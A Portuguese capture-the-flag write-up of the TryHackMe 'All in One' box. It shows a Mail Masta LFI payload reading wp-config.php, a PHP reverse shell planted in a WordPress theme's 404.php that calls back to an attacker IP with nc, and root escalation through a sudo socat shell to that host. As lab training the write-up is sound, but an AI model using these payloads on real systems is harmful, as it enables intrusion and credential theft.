# All in One — TryHackMe

- **Plataforma:** TryHackMe
- **Objetivo:** Obter acesso inicial, escalar privilégios até `root` e capturar as flags.
- **Data:** 04/11/2026 *(extraída do log do Nmap)*

---

## 1. Reconhecimento e Varredura

Iniciei com uma varredura `nmap`:

```bash
nmap -sSV -sS 10.66.161.118
```

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-04 16:28 -0500
Nmap scan report for 10.66.161.118
Host is up (0.17s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

Verifiquei o FTP com usuário `anonymous`, mas o diretório estava vazio.

## 2. Enumeração Web e WordPress

Na porta `80`, havia apenas a página padrão do Apache. Rodei o `dirsearch`:

```bash
dirsearch -u http://10.66.161.118/ -w /usr/share/wordlists/DnsSubDomain/subdomains-top1million-110000.txt -t 100 2>&1
```

Encontrei o diretório `/wordpress/` (com painel de login em `/wordpress/wp-admin/`).

Executei o `wpscan` para enumerar plugins:

```bash
wpscan --url http://10.66.161.118/wordpress -e ap
```

Principais achados:
- **Tema:** `twentytwenty` (versão `1.5`, desatualizado)
- **Plugins:** `mail-masta 1.0`, `reflex-gallery 3.1.7`, `akismet 4.1.6`

Busquei exploits conhecidos com `searchsploit`:

```bash
searchsploit akismet 4.1.6
searchsploit reflex-gallery 3.1.7
searchsploit mail-masta 1.0
```

O plugin **Mail Masta 1.0** possui uma vulnerabilidade conhecida de **Local File Inclusion (LFI)**:

```php
// /inc/campaign/count_of_send.php (linha 4)
include($_GET['pl']);
```

## 3. Exploração (LFI → Credenciais → RCE no Tema 404.php)

Como a leitura direta de `wp-config.php` não retornava saída visível, utilizei um *wrapper* PHP em Base64:

```text
http://10.66.161.118/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=php://filter/convert.base64-encode/resource=../../../../../wp-config.php
```

Decodificando a resposta em Base64, obtive as credenciais do banco de dados:

```php
define( 'DB_USER', 'elyana' );
define( 'DB_PASSWORD', 'H@ckme@123' );
```

*(Nota de segurança: as chaves e salts `AUTH_KEY`/`SECURE_AUTH_KEY`/etc. do `wp-config.php` foram omitidas.)*

Testei a reutilização da senha no SSH (sem sucesso) e no painel administrativo do WordPress — onde funcionou!

Como o upload de arquivos `.php` pela aba **Media** era bloqueado, acessei a edição do tema **Twenty Twenty** e modifiquei o template `404.php`, adicionando primeiro um teste de comando (`system('ls')`) e acessando uma URL inexistente (`/wordpress/index.php/teste2/`).

> _[Nota: captura de tela original do Notion removida neste export.]_

Confirmada a execução remota de comandos (RCE), substituí o payload por uma *reverse shell*:

```php
<?php system("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.142.194 2727 >/tmp/f"); ?>
```

## 4. Movimento Lateral e Escalação de Privilégios

No diretório `/home/elyana`, havia `hint.txt` informando que a senha de `elyana` estava escondida no sistema.

Busquei arquivos contendo `password` ou `elyana`:

```bash
grep -rliE "password|elyana" /var/www /opt /etc 2>/dev/null
```

Encontrei `/etc/mysql/conf.d/private.txt` com as credenciais:

```text
user: elyana
password: E@syR18ght
```

Acessando via SSH com `elyana`, capturei a flag de usuário:

- **Flag de usuário (`user.txt`, em Base64):** `<FLAG_REDACTED>`

Em seguida, verifiquei as permissões de `sudo`:

```bash
sudo -l
```

Saída:

```text
User elyana may run the following commands on ip-10-66-161-118:
    (ALL) NOPASSWD: /usr/bin/socat
```

Como o `socat` permite encaminhamento bidirecional de comandos/terminais, executei:

```bash
# Na máquina atacante (Kali):
socat file:`tty`,raw,echo=0 tcp-listen:4444

# No alvo:
sudo socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:192.168.142.194:4444
```

Obtive acesso `root` e capturei a última flag:

- **Flag de root (`root.txt`, em Base64):** `<FLAG_REDACTED>`
